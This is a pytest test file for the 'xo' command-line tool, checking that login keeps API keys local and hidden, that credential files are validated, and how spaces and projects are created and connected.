    login.route("GET", "/me", body={"success": True, "data": {"id": "user_1", "username": "x" * 110 + KEY}})
    code, _, err = run(capsys, "login")
    assert code == 0 and KEY[:8] not in err and "logged in as " + "x" * 108 in err


def test_login_names_the_url_before_it_reads_the_key(login, capsys, monkeypatch):
    import io

    class Typed(io.StringIO):
        def readline(self, *a):
            assert "logging in to" in capsys.readouterr().err  # already on screen
            return super().readline(*a)
    monkeypatch.setattr("sys.stdin", Typed(KEY + "\n"))
    assert cli.main(["login"]) == 0


def test_the_saved_key_is_never_sent_to_another_url(login, capsys, monkeypatch):
    assert run(capsys, "login")[0] == 0
    monkeypatch.setenv("XO_URL", "http://127.0.0.1:9")
    code, _, err = run(capsys, "me")
    assert code == 1 and len(sent(login)) == 3
    assert err == (f"xo: the key xo login saved is only sent to {login.base}, not http://127.0.0.1:9; "
                   "run xo login --url http://127.0.0.1:9 to use this address\n")
    monkeypatch.delenv("XO_URL")
    code, _, err = run(capsys, "--url", "http://localhost:9", "spaces", "--space-id", "s1")
    assert code == 1 and "only sent to" in err and len(sent(login)) == 3


def test_later_commands_use_the_saved_url(login, capsys, monkeypatch):
    assert run(capsys, "login")[0] == 0
    monkeypatch.delenv("XO_URL")  # nothing set now: the saved URL, not https://xo.quirq.dev
    login.route("GET", "/api/core/v1/spaces/s1", body={"success": True, "data": {}})
    assert run(capsys, "spaces", "--space-id", "s1")[0] == 0
    assert sent(login)[-1]["path"] == "/api/core/v1/spaces/s1"
    assert run(capsys, "me")[0] == 0


def test_login_url_flag_is_saved(login, capsys, config_home, monkeypatch):
    monkeypatch.delenv("XO_URL")
    assert run(capsys, "login", "--url", login.base + "/")[0] == 0
    assert json.loads((config_home / "xo" / "credentials").read_text())["url"] == login.base


def test_a_key_from_the_variable_follows_the_url(login, capsys, monkeypatch):
    assert run(capsys, "login")[0] == 0
    monkeypatch.setenv("XO_API_KEY", "ak_from_variable")
    monkeypatch.setenv("XO_URL", "http://127.0.0.1:9")
    code, _, err = run(capsys, "me")
    assert code == 1 and "could not reach http://127.0.0.1:9" in err  # tried, with the variable's key


@pytest.mark.parametrize("text", ["ak_old_plain_key\n", "{}", '{"url": "", "key": "k"}', "[1]"])
def test_a_saved_file_xo_did_not_write_is_refused(login, capsys, config_home, text):
    import os
    (config_home / "xo").mkdir(parents=True)
    path = config_home / "xo" / "credentials"
    path.write_text(text)
    os.chmod(path, 0o600)
    code, _, err = run(capsys, "me")
    assert code == 1 and sent(login) == []
    assert err == f"xo: {path} is not a file xo login wrote; run xo logout, then xo login\n"
    assert run(capsys, "login")[0] == 0  # login replaces it
    assert json.loads(path.read_text())["key"] == KEY


def test_a_saved_file_another_user_owns_is_refused(login, capsys, monkeypatch):
    import os
    assert run(capsys, "login")[0] == 0
    uid = os.getuid()
    monkeypatch.setattr(os, "getuid", lambda: uid + 1)
    code, _, err = run(capsys, "me")
    assert code == 1 and "can be read by other users" in err


def test_control_characters_in_the_name_are_dropped(login, capsys):
    login.route("GET", "/me", body={"success": True, "data": {"id": "user_1", "username": "sam\x1b[31m\x07\r"}})
    err = run(capsys, "login")[2]
    assert "logged in as sam[31m (user_1);" in err and "\x1b" not in err and "\x07" not in err


def test_a_failed_save_leaves_no_temp_file(login, capsys, config_home, monkeypatch):
    import os

    def refuse(*a):
        raise OSError(28, "No space left on device")
    monkeypatch.setattr(os, "replace", refuse)
    code, _, err = run(capsys, "login")
    assert code == 1 and "cannot save the key to" in err and "No space left on device" in err
    assert list((config_home / "xo").iterdir()) == []


def test_a_fifo_or_folder_at_the_saved_path_is_refused(login, capsys, config_home):
    import os
    folder = config_home / "xo"
    folder.mkdir(parents=True)
    os.mkfifo(folder / "credentials", 0o600)
    code, _, err = run(capsys, "me")  # would hang if it waited for a writer
    assert code == 1 and err == f"xo: {folder / 'credentials'} is not a file xo login wrote; run xo logout, then xo login\n"
    os.unlink(folder / "credentials")
    (folder / "credentials").mkdir()
    code, _, err = run(capsys, "me", "--dry-run")
    assert code == 0  # a dry run needs no key
    code, _, err = run(capsys, "me")
    assert code == 1 and "is not a file xo login wrote" in err
    code, _, err = run(capsys, "logout")
    assert code == 1 and "is a folder, not a file xo login wrote; remove it yourself" in err


def test_a_strict_umask_still_leaves_a_readable_key(login, capsys, config_home):
    import os
    import stat
    old = os.umask(0o477)
    try:
        assert run(capsys, "login")[0] == 0
    finally:
        os.umask(old)
    assert stat.S_IMODE(os.stat(config_home / "xo" / "credentials").st_mode) == 0o600
    assert run(capsys, "me")[0] == 0


# --- xo login across services, xo status ---------------------------------------------------------

SERVED = {"success": True, "data": {"schema": "xo-services/2", "xo": {"url": "https://dev.xo.builders"},
                                    "me": {"url": "https://me.invalid"}}}


def test_one_login_covers_every_service(login, capsys, monkeypatch, config_home):
    login.route("GET", "/config", body=SERVED)
    code, _, err = run(capsys, "login")
    assert code == 0
    assert f"xo:   me     {login.base} (the xo server; your XO key is only sent here)\n" in err
    assert ("xo:   xo     https://dev.xo.builders (creates and xo spaces --space-id; your key reaches it through the "
            "xo server)\n") in err
    assert "xo: me: logged in as sam (user_1)" in err and "coder" not in err
    saved = json.loads((config_home / "xo" / "services").read_text())
    assert saved == {"me": login.base, "xo": "https://dev.xo.builders"}
    assert "Authorization" not in login.requests[0]["headers"] and login.requests[0]["path"] == "/config"


def test_a_served_or_saved_me_never_changes_where_the_key_goes(login, capsys, monkeypatch, config_home):
    from xo import client, services
    monkeypatch.delenv("XO_URL")
    monkeypatch.setattr(client, "DEFAULT_URL", login.base)  # the default address, without the network
    services.save_addresses({"me": "https://saved-me.invalid"})  # no credentials file: a first login
    login.route("GET", "/config", body=SERVED)
    code, _, err = run(capsys, "login", "xo")
    assert code == 0 and sent(login) and all(r["headers"].get("Authorization") == f"Bearer {KEY}" for r in sent(login))
    assert ".invalid" not in err
    assert json.loads((config_home / "xo" / "credentials").read_text())["url"] == login.base
    code, out, err = run(capsys, "status")
    assert code == 0 and ".invalid" not in out + err


def test_login_one_service(login, capsys, monkeypatch):
    for name in ("xo", "me", "xo-server", "xo-platform"):  # the last two are the names before xo-services/2
        login.typed(KEY + "\n")
        code, _, err = run(capsys, "login", name)
        assert code == 0 and "xo: me: " in err and "logged in" in err and "github:" not in err


def test_a_list_that_still_names_coder_is_used(login, capsys, config_home):
    # A server from before coder left the list: its coder entry is skipped and the rest is used.
    login.route("GET", "/config", body={"success": True, "data": {"schema": "xo-services/2", "xo": {
        "url": "https://dev.xo.builders", "coder": {"url": "https://dev-coder.xo.builders"}}}})
    code, _, err = run(capsys, "login", "xo")
    assert code == 0 and "xo:   xo     https://dev.xo.builders" in err
    assert "skipped the xo coder service" in err and "xo: me: logged in" in err


def test_coder_is_not_a_command(capsys):
    with pytest.raises(SystemExit) as e:
        cli.main(["coder", "list"])
    assert e.value.code == 2 and "invalid choice" in capsys.readouterr().err


def test_without_a_terminal_the_answer_is_no(monkeypatch):
    import io
    monkeypatch.setattr("sys.stdin", io.StringIO("y\n"))
    assert cli._ask("Use it?") is False


def test_status_shows_each_service_and_never_a_key(login, capsys, monkeypatch):
    code, out, _ = run(capsys, "status")
    assert code == 0
    lines = out.splitlines()
    assert lines[0].split()[:2] == ["me", login.base]
    assert "not logged in; run xo login" in lines[0]
    assert lines[1].startswith("xo     https://dev.xo.builders")
    assert lines[2].startswith("github ") and len(lines) == 3 and "coder" not in out
    assert run(capsys, "login")[0] == 0
    out = run(capsys, "status")[1]
    assert "key saved by xo login" in out and KEY not in out


def test_status_is_a_reserved_command():
    from xo import commands, spec
    op = spec.operations({"paths": {"/status": {"get": {"operationId": "syntheticOperation"}}}})[0]
    assert commands.command_of(op) == "status-api"


# --- create, connect, list: projects and spaces through the xo server ---------------------------

SPACE = {"name": "dev", "kind": "claude-code", "id": "sp-1", "rev": 1, "projects": []}


def test_create_space_sends_the_kinds_body_to_the_xo_server(core, capsys):
    core.route("POST", "/me/spaces", body={"success": True, "data": {"space": SPACE, "xo": {"id": "sp-1"}}})
    secret = "sk-ant-provider-secret-never-printed"
    code, out, err = run(capsys, "create", "space", "dev", "claude-code", "--volume-size", "20",
                         "--providers-anthropic-api-key", secret)
    assert code == 0 and json.loads(out)["data"]["space"] == SPACE
    assert [(r["method"], r["path"]) for r in core.requests] == [("POST", "/me/spaces")]
    body = core.requests[0]["body"]
    assert (body["kind"], body["name"]) == ("claude-code", "dev")
    assert body["body"]["name"] == "dev" and body["body"]["providers"]["anthropic"]["apiKey"] == secret
    assert secret not in out and secret not in err and "copy of this API key" in err


def test_create_space_dry_run_hides_provider_keys(core, capsys):
    secret = "sk-ant-provider-secret-never-printed"
    code, out, err = run(capsys, "create", "space", "dev", "claude-code", "--volume-size", "20",
                         "--providers-anthropic-api-key", secret, "--dry-run")
    assert code == 0 and core.requests == [] and secret not in out
    assert json.loads(out)["body"]["body"]["providers"]["anthropic"]["apiKey"] == "<hidden>"


@pytest.mark.parametrize("name", ["-x", "a b", "../x", "dot.name", "under_score", "a" * 33, "new", "Create"])
def test_create_space_refuses_a_bad_name_before_sending(core, capsys, name):
    assert _refused(capsys, "create", "space", name, "claude-code", "--volume-size", "1") and core.requests == []


def test_create_space_records_the_lowercase_name_xo_uses(core, capsys):
    core.route("POST", "/me/spaces", body={"success": True, "data": {"space": SPACE, "xo": {"id": "sp-1"}}})
    code, _, err = run(capsys, "create", "space", "MyDev", "codex", "--volume-size", "20")
    body = core.requests[0]["body"]
    assert code == 0 and body["name"] == "mydev" and body["body"]["name"] == "mydev"
    assert "lowercase, so this space is mydev" in err


def test_create_space_says_a_name_field_comes_from_the_command_line(core, capsys):
    code, _, err = run(capsys, "create", "space", "dev", "codex", "--volume-size", "20", "--field", "name=other")
    assert code != 0 and "--field" in err and core.requests == []


def test_create_space_with_no_kind_makes_this_folder_a_space_on_github(xs, capsys, github):
    made = {**SPACE, "name": "my.space", "kind": None, "id": None, "rev": 1}
    xs.route("POST", "/me/spaces/connect", body={"success": True, "data": {"space": made}})
    git("init", "-q", "My.Space/notes")
    Path("My.Space/notes/n.txt").write_text("n\n")
    git("init", "-q", "--bare", str(github.root / "me/my.space"))
    code, out, err = run(capsys, "create", "space", "My.Space", "--owner", "me", "--yes")
    assert code == 0 and json.loads(out)["pushed"] is True and json.loads(out)["github"] == "me/my.space"
    assert "lowercase, as on XO and GitHub, so this space is my.space" in err
    assert "a space on github.com/me/my.space: each git repository here becomes its own branch" in err
    assert Path("My.Space/.git").is_dir() and not Path(".git").exists()
    assert [(r["method"], r["path"], r["body"]) for r in xs.requests] == [
        ("POST", "/me/spaces/connect", {"name": "my.space"})]
    assert git(f"--git-dir={github.root / 'me/my.space'}", "show", "notes:n.txt") == "n"


def test_create_space_with_no_kind_asks_first_and_needs_a_terminal_or_yes(xs, capsys, github):
    git("init", "-q", "dev/notes")
    code, _, err = run(capsys, "create", "space", "dev", "--owner", "me")  # no terminal: the answer is no
    assert code == 1 and "nothing was made" in err and not Path("dev/.git").exists() and xs.requests == []


def test_create_space_with_no_kind_still_works_when_it_is_already_in_your_spaces(xs, capsys, github):
    xs.route("POST", "/me/spaces/connect", status=409, body={"success": False,
                                                             "error": "You already have a space named dev"})
    git("init", "-q", "dev/notes")
    Path("dev/notes/n.txt").write_text("n\n")
    git("init", "-q", "--bare", str(github.root / "me/dev"))
    code, _, err = run(capsys, "create", "space", "dev", "--owner", "me", "--yes")
    assert code == 0 and "was not added to your spaces" not in err


@pytest.mark.parametrize("name", ["../x", "-x", "a b", ".hidden", "codex", "New", "/abs", "a/b", "x.git"])
def test_create_space_with_no_kind_refuses_a_bad_name(xs, capsys, github, name):
    assert _refused(capsys, "create", "space", name, "--owner", "me", "--yes") and xs.requests == []
    assert not Path(".git").exists()


def test_create_space_with_no_kind_needs_a_github_owner(xs, capsys, github, monkeypatch):
    monkeypatch.setattr(cli.github, "installed", lambda: False)
    Path("dev").mkdir()
    code, _, err = run(capsys, "create", "space", "dev", "--yes")  # no hub, and GitHub only when asked
    assert code == 1 and "xo login found none" in err and "--github" in err and not Path("dev/.git").exists()
    for flag in ("--github", "--gh"):
        code, _, err = run(capsys, "create", "space", "dev", flag, "--yes")
        assert code == 1 and "run xo login github, or say whose it is with --owner OWNER" in err
    code, _, err = run(capsys, "create", "space", "dev", "--owner=-bad", "--yes")
    assert code == 1 and "--owner is a GitHub user or organization name" in err


def test_create_space_with_no_kind_records_the_space_only_once_it_is_pushed(xs, capsys, github):
    git("init", "-q", "typo/notes")
    Path("typo/notes/n.txt").write_text("n\n")
    code, out, err = run(capsys, "create", "space", "typo", "--owner", "me", "--yes")  # no repo, no terminal
    assert code == 0 and json.loads(out)["pushed"] is False and xs.requests == []
    assert "space typo goes in your spaces once it is pushed" in err


def test_create_space_with_no_name_makes_this_folder_the_space_named_after_it(xs, capsys, github, monkeypatch):
    xs.route("POST", "/me/spaces/connect", body={"success": True, "data": {"space": SPACE}})
    git("init", "-q", "Work/notes")
    Path("Work/notes/n.txt").write_text("n\n")
    git("init", "-q", "--bare", str(github.root / "me/work"))
    monkeypatch.chdir("Work")
    code, out, err = run(capsys, "create", "space", "--owner", "me", "--yes")
    assert code == 0 and json.loads(out)["github"] == "me/work" and json.loads(out)["pushed"] is True
    assert "this space is work" in err and Path(".git").is_dir()
    assert [r["body"] for r in xs.requests] == [{"name": "work"}]
    git("init", "-q", "more")  # again, with no name: the space keeps its name
    code, out, _ = run(capsys, "create", "space", "--owner", "me", "--yes")
    assert code == 0 and list(json.loads(out)["branches"]) == ["more", "notes"]


def test_create_space_with_no_name_refuses_a_folder_name_that_is_not_a_space_name(xs, capsys, github, monkeypatch):
    Path("a b").mkdir()
    monkeypatch.chdir("a b")
    code, _, err = run(capsys, "create", "space", "--owner", "me", "--yes")
    assert code == 1 and "this folder's name, a b, is not a space name" in err and not Path(".git").exists()


def test_create_space_with_a_name_makes_the_folder_when_it_is_missing(xs, capsys, github, monkeypatch):
    xs.route("POST", "/me/spaces/connect", body={"success": True, "data": {"space": SPACE}})
    git("init", "-q", "notes")  # here, not in ./dev: not part of the new space
    git("init", "-q", "--bare", str(github.root / "me/dev"))
    code, out, err = run(capsys, "create", "space", "dev", "--owner", "me", "--yes")
    assert code == 0 and json.loads(out)["pushed"] is True and json.loads(out)["branches"] == {}
    assert "there is no such folder yet, so xo makes it" in err and Path("dev/.git").is_dir()
    assert not Path(".git").exists() and [r["body"] for r in xs.requests] == [{"name": "dev"}]
    assert git(f"--git-dir={github.root / 'me/dev'}", "ls-tree", "--name-only", "main").split() == [
        "README.md", "update", "xo-space.json"]
    git("init", "-q", "dev/notes")  # a repository put in it later becomes a branch on the next run
    Path("dev/notes/n.txt").write_text("n\n")
    monkeypatch.chdir("dev")
    code, out, _ = run(capsys, "create", "space", "--owner", "me", "--yes")
    assert code == 0 and list(json.loads(out)["branches"]) == ["notes"]


def test_create_space_with_a_name_leaves_nothing_behind_when_it_stops(xs, capsys, github):
    code, _, err = run(capsys, "create", "space", "dev", "--owner", "me")  # no terminal: the answer is no
    assert code == 1 and "nothing was made" in err and not Path("dev").exists() and xs.requests == []
    Path("file").write_text("x\n")
    code, _, err = run(capsys, "create", "space", "file", "--owner", "me", "--yes")
    assert code == 1 and "./file is a file, not a folder" in err


def test_create_space_with_its_own_name_inside_the_space_points_to_no_name(xs, capsys, github, monkeypatch):
    git("init", "-q", "dev/notes")
    git("init", "-q", "--bare", str(github.root / "me/dev"))
    run(capsys, "create", "space", "dev", "--owner", "me", "--yes")
    monkeypatch.chdir("dev")
    code, _, err = run(capsys, "create", "space", "dev", "--owner", "me", "--yes")  # an older update script
    assert code == 1 and "this folder is already space dev: run xo create space with no NAME" in err
    assert not Path("dev").exists()


def test_create_space_attaches_to_the_folders_own_repository_and_its_github_origin(xs, capsys, github):
    xs.route("POST", "/me/spaces/connect", body={"success": True, "data": {"space": SPACE}})
    git("init", "-q", "-b", "main", "dev")
    git("commit", "-q", "--allow-empty", "-m", "mine", cwd="dev")
    git("remote", "add", "origin", "https://github.com/alice/dev-monorepo.git", cwd="dev")
    git("init", "-q", "dev/notes")
    Path("dev/notes/n.txt").write_text("n\n")
    git("init", "-q", "--bare", str(github.root / "alice/dev-monorepo"))
    code, _, err = run(capsys, "create", "space", "dev", "--owner", "me", "--yes")
    assert code == 1 and "origin is github.com/alice/dev-monorepo, not one of me's" in err
    code, out, err = run(capsys, "create", "space", "dev", "--gh", "--yes")  # no gh login needed: origin says whose
    assert code == 0 and json.loads(out)["github"] == "alice/dev-monorepo" and json.loads(out)["index"] == "xo-space"
    assert "the space dev goes on github.com/alice/dev-monorepo, ./.git's origin" in err
    assert git(f"--git-dir={github.root / 'alice/dev-monorepo'}", "show", "notes:n.txt") == "n"
    assert [r["body"] for r in xs.requests] == [{"name": "dev"}]


@pytest.mark.parametrize("typed,goes_on", [("\n", True), ("y\n", True), ("n\n", False), ("stop\n", False),
                                           ("no thanks\n", False)])
def test_waiting_for_the_repository_goes_on_only_at_enter(monkeypatch, capsys, typed, goes_on):
    monkeypatch.setattr(cli.sys, "stdin", io.StringIO(typed))
    monkeypatch.setattr(cli.sys.stdin, "isatty", lambda: True, raising=False)
    monkeypatch.setattr(cli.sys.stderr, "isatty", lambda: True, raising=False)
    assert cli._wait("Press Enter once it exists, or n to stop here") is goes_on


def test_connect_repo_renames_a_folder_whose_name_differs_only_in_case(xs, capsys, github):
    xs.route("POST", "/me/projects/connect", body={"success": True, "data": {"projects": ["quirq-ai/notes"]}})
    git("init", "-q", "Notes")
    code, _, err = run(capsys, "connect", "project:Notes", "--repo", "https://github.com/quirq-ai/notes")
    assert code == 0 and "./Notes renamed ./notes" in err
    assert sorted(p.name for p in Path(".").iterdir() if p.name.lower() == "notes") == ["notes"]


def test_connect_repo_leaves_both_folders_when_the_case_only_rename_cannot_finish(xs, capsys, github, monkeypatch):
    xs.route("POST", "/me/projects/connect", body={"success": True, "data": {"projects": ["quirq-ai/notes"]}})
    git("init", "-q", "Notes")
    git("init", "-q", "notes")
    Path("notes/keep").write_text("x")
    code, _, err = run(capsys, "connect", "project:Notes", "--repo", "https://github.com/quirq-ai/notes")
    assert code == 0 and "./notes already exists, so ./Notes was not moved there" in err
    assert Path("Notes/.git").exists() and Path("notes/keep").exists() and not Path("Notes.xo-moving").exists()
    shutil.rmtree("notes")
    real = Path.rename

    def second_step_fails(self, target):
        if self.name.endswith(".xo-moving") and Path(target).name == "notes":
            raise OSError(13, "Permission denied")
        return real(self, target)
    monkeypatch.setattr(Path, "rename", second_step_fails)
    code, _, err = run(capsys, "connect", "project:Notes", "--repo", "https://github.com/quirq-ai/notes")
    assert code == 0 and "./Notes could not be renamed ./notes (Permission denied); rename it yourself" in err
    assert Path("Notes/.git").exists() and not Path("Notes.xo-moving").exists()


def test_connect_project_and_space(xs, capsys):
    xs.route("POST", "/me/spaces/dev/projects", body={"success": True, "data": {"space": SPACE}})
    xs.route("POST", "/me/spaces/connect", body={"success": True, "data": {"space": SPACE}})
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["quirq-ai/xo", "notes", "o/r"]}})
    xs.route("GET", "/me/spaces", body={"success": True, "data": {"spaces": [SPACE]}})
    assert run(capsys, "connect", "project:quirq-ai/xo", "space:dev", "--ref", "v1.2")[0] == 0
    assert run(capsys, "connect", "project:notes", "space:dev")[0] == 0
    assert run(capsys, "connect", "project:R", "space:dev")[0] == 0  # o/r, called by its repo's name
    assert run(capsys, "connect", "space:dev")[0] == 0
    assert run(capsys, "connect", "space:old", "--id", "sp-1")[0] == 0
    assert [(r["path"], r["body"]) for r in xs.requests if r["method"] == "POST"] == [
        ("/me/spaces/dev/projects", {"project": "quirq-ai/xo", "ref": "v1.2"}),
        ("/me/spaces/dev/projects", {"project": "notes"}), ("/me/spaces/dev/projects", {"project": "o/r"}),
        ("/me/spaces/connect", {"name": "dev"}), ("/me/spaces/connect", {"name": "old", "id": "sp-1"})]


def test_connect_tells_projects_and_spaces_apart_by_name(xs, capsys):
    xs.route("POST", "/me/spaces/test2/projects", body={"success": True, "data": {"space": SPACE}})
    xs.route("POST", "/me/spaces/connect", body={"success": True, "data": {"space": SPACE}})
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["juanfont/headscale", "notes"]}})
    assert run(capsys, "connect", "headscale", "test2")[0] == 0
    assert run(capsys, "connect", "test2", "headscale", "--ref", "v1")[0] == 0  # either order
    assert run(capsys, "connect", "notes", "space:test2")[0] == 0
    assert run(capsys, "connect", "project:notes", "test2")[0] == 0
    assert run(capsys, "connect", "space:test2", "notes")[0] == 0
    assert run(capsys, "connect", "test2")[0] == 0
    assert run(capsys, "connect", "old", "--id", "sp-1")[0] == 0
    assert [(r["path"], r["body"]) for r in xs.requests if r["method"] == "POST"] == [
        ("/me/spaces/test2/projects", {"project": "juanfont/headscale"}),
        ("/me/spaces/test2/projects", {"project": "juanfont/headscale", "ref": "v1"}),
        ("/me/spaces/test2/projects", {"project": "notes"}), ("/me/spaces/test2/projects", {"project": "notes"}),
        ("/me/spaces/test2/projects", {"project": "notes"}),
        ("/me/spaces/connect", {"name": "test2"}), ("/me/spaces/connect", {"name": "old", "id": "sp-1"})]
    gets = [r for r in xs.requests if r["method"] == "GET"]
    assert len(gets) == 7 and all(r["path"] == "/me/projects" for r in gets)  # one read per connect


def test_connect_one_bare_name_of_a_project_is_not_made_a_space(xs, capsys):
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["juanfont/headscale"]}})
    code, _, err = run(capsys, "connect", "headscale")
    assert code == 1 and "headscale is one of your projects" in err and "xo connect headscale SPACE" in err
    assert [r["method"] for r in xs.requests] == ["GET"]


def test_connect_bare_name_with_repo_is_a_project(xs, capsys, github):
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": []}})
    xs.route("POST", "/me/projects", body={"success": True, "data": {"projects": ["my-notes"]}})
    xs.route("POST", "/me/projects/connect", body={"success": True, "data": {"projects": ["quirq-ai/notes"]}})
    assert run(capsys, "create", "project", "my-notes")[0] == 0
    code, out, _ = run(capsys, "connect", "my-notes", "--repo", "https://github.com/quirq-ai/notes")
    assert code == 0 and json.loads(out) == [{"name": "notes", "owner": "quirq-ai"}]
    assert xs.requests[-1]["body"] == {"name": "my-notes", "repo": "quirq-ai/notes"}
    assert Path("notes/.git").is_dir()


@pytest.mark.parametrize("answer", [
    {"status": 401, "body": {"success": False, "error": "bad key"}},
    {"status": 429, "body": {"success": False, "error": "slow down"}},
    {"status": 500, "body": {"success": False, "error": "boom"}},
    {"status": 200, "body": "<html>not json</html>"},
    {"status": 200, "body": {"success": True, "data": {"projects": "x"}}},
    {"status": 200, "body": {"success": True, "data": {"projects": [{"name": "headscale"}]}}}])
@pytest.mark.parametrize("argv", [["headscale", "test2"], ["test2", "headscale"], ["test3"], ["headscale"]])
def test_connect_bare_names_send_nothing_when_the_projects_list_cannot_be_read(xs, capsys, answer, argv):
    xs.route("GET", "/me/projects", **answer)
    xs.route("POST", "/me/spaces/connect", body={"success": True, "data": {"space": SPACE}})
    xs.route("POST", "/me/spaces/test2/projects", body={"success": True, "data": {"space": SPACE}})
    code, out, err = run(capsys, "connect", *argv)
    assert code == 1 and out == "" and err.strip()
    assert [r["method"] for r in xs.requests] == ["GET"]


def test_connect_two_project_names_go_by_which_one_is_a_space(xs, capsys):
    xs.route("GET", "/me/projects", body={"success": True, "data": {
        "projects": ["notes", "dev", "juanfont/headscale"]}})
    xs.route("GET", "/me/spaces", body={"success": True, "data": {"spaces": [
        {"name": "dev", "rev": 1, "projects": []}, {"name": "test2", "rev": 1, "projects": []}]}})
    xs.route("POST", "/me/spaces/dev/projects", body={"success": True, "data": {"space": SPACE}})
    assert run(capsys, "connect", "dev", "headscale")[0] == 0  # dev is the space: headscale in dev
    assert run(capsys, "connect", "headscale", "dev")[0] == 0
    assert [(r["path"], r["body"]) for r in xs.requests if r["method"] == "POST"] == [
        ("/me/spaces/dev/projects", {"project": "juanfont/headscale"})] * 2
    xs.requests.clear()
    code, _, err = run(capsys, "connect", "notes", "headscale")  # neither is a space
    assert code == 1 and "notes and headscale are both your projects and neither is a space" in err
    assert "make the space first with xo connect space:NAME" in err and "project:P space:S" not in err
    assert [r["path"] for r in xs.requests] == ["/me/projects", "/me/spaces"]


@pytest.mark.parametrize("answer", [
    {"status": 500, "body": {"success": False, "error": "boom"}},
    {"status": 200, "body": "<html>not json</html>"},
    {"status": 200, "body": {"success": True, "data": {"spaces": ["dev"]}}},
    {"status": 200, "body": {"success": True, "data": {"spaces": [{"rev": 1}]}}}])
def test_connect_two_project_names_send_nothing_when_the_spaces_list_cannot_be_read(xs, capsys, answer):
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["dev", "juanfont/headscale"]}})
    xs.route("GET", "/me/spaces", **answer)
    xs.route("POST", "/me/spaces/dev/projects", body={"success": True, "data": {"space": SPACE}})
    xs.route("POST", "/me/spaces/headscale/projects", body={"success": True, "data": {"space": SPACE}})
    code, out, err = run(capsys, "connect", "dev", "headscale")
    assert code == 1 and out == "" and err.strip()
    if answer["status"] == 200 and isinstance(answer["body"], dict):
        assert "the xo server's spaces list is not a list of spaces" in err
    assert [(r["method"], r["path"]) for r in xs.requests] == [("GET", "/me/projects"), ("GET", "/me/spaces")]


def test_connect_two_project_names_match_a_space_in_any_case(xs, capsys):
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["dev", "juanfont/headscale"]}})
    xs.route("GET", "/me/spaces", body={"success": True, "data": {"spaces": [{"name": "DEV", "rev": 1}]}})
    xs.route("POST", "/me/spaces/dev/projects", body={"success": True, "data": {"space": SPACE}})
    assert run(capsys, "connect", "headscale", "dev")[0] == 0
    assert [(r["path"], r["body"]) for r in xs.requests if r["method"] == "POST"] == [
        ("/me/spaces/dev/projects", {"project": "juanfont/headscale"})]


def test_connect_two_project_names_that_are_both_spaces_are_refused(xs, capsys):
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["notes", "dev"]}})
    xs.route("GET", "/me/spaces", body={"success": True, "data": {"spaces": [
        {"name": "dev", "rev": 1, "projects": []}, {"name": "notes", "rev": 1, "projects": []}]}})
    code, _, err = run(capsys, "connect", "dev", "notes")
    assert code == 1 and "both spaces" in err and "project:P space:S" in err
    assert all(r["method"] == "GET" for r in xs.requests)


def test_connect_bare_names_ask_which_project_when_two_repos_share_a_name(xs, capsys):
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["alice/tool", "bob/Tool"]}})
    code, _, err = run(capsys, "connect", "test2", "tool")
    assert code == 1 and "tool could be alice/tool or bob/Tool" in err
    assert [r["method"] for r in xs.requests] == ["GET"]


def test_connect_one_bare_name_matches_projects_in_any_case(xs, capsys):
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["juanfont/headscale"]}})
    code, _, err = run(capsys, "connect", "Headscale")
    assert code == 1 and "Headscale is one of your projects" in err
    assert [r["method"] for r in xs.requests] == ["GET"]


def test_connect_a_project_shaped_name_alone_says_to_give_a_space(xs, capsys):
    code, _, err = run(capsys, "connect", "juanfont/headscale")
    assert code == 1 and "juanfont/headscale looks like a project" in err and xs.requests == []


def test_connect_to_a_missing_space_says_how_to_make_it(xs, capsys):
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["notes"]}})
    xs.route("POST", "/me/spaces/test9/projects", status=404,
             body={"success": False, "error": "You have no space named test9"})
    code, _, err = run(capsys, "connect", "notes", "test9")
    assert code == 1 and "You have no space named test9" in err
    assert "xo connect space:test9" in err and "xo create space test9" in err


@pytest.mark.parametrize("space, here", [("codex", False), ("Codex", False), ("new", False), ("test9", True),
                                         ("Test9", True)])
def test_connect_missing_space_hint_leaves_out_a_create_that_would_be_refused(xs, capsys, space, here,
                                                                             tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    if here:
        Path(space.lower()).mkdir()
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["notes"]}})
    xs.route("POST", f"/me/spaces/{space}/projects", status=404,
             body={"success": False, "error": f"You have no space named {space}"})
    code, _, err = run(capsys, "connect", "notes", space)
    assert code == 1 and f"xo connect space:{space}" in err and "xo create space" not in err


@pytest.mark.parametrize("space, hint", [("NoSpace", "or xo create space nospace [KIND]"),
                                         ("my_space.2", "or xo create space my_space.2\n"),
                                         ("s" * 40, "or xo create space " + "s" * 40 + "\n")])
def test_connect_missing_space_hint_names_the_create_xo_would_take(xs, capsys, space, hint, tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["notes"]}})
    xs.route("POST", f"/me/spaces/{space}/projects", status=404,
             body={"success": False, "error": f"You have no space named {space}"})
    code, _, err = run(capsys, "connect", "notes", space)
    assert code == 1 and hint in err


def test_connect_hints_quote_a_project_name_with_a_space(xs, capsys):
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["my notes"]}})
    code, _, err = run(capsys, "connect", "my notes")
    assert code == 1 and "xo connect 'my notes' SPACE" in err


def test_connect_space_then_project_prefixed_the_other_way_round(xs, capsys):
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["notes"]}})
    xs.route("POST", "/me/spaces/test2/projects", body={"success": True, "data": {"space": SPACE}})
    assert run(capsys, "connect", "test2", "project:notes")[0] == 0
    assert [(r["path"], r["body"]) for r in xs.requests if r["method"] == "POST"] == [
        ("/me/spaces/test2/projects", {"project": "notes"})]


def test_connect_asks_which_project_when_two_repos_share_a_name(xs, capsys):
    xs.route("GET", "/me/projects", body={"success": True, "data": {
        "projects": ["juanfont/headscale", "alice/headscale"]}})
    code, _, err = run(capsys, "connect", "project:headscale", "space:dev")
    assert code == 1 and "headscale could be juanfont/headscale or alice/headscale" in err
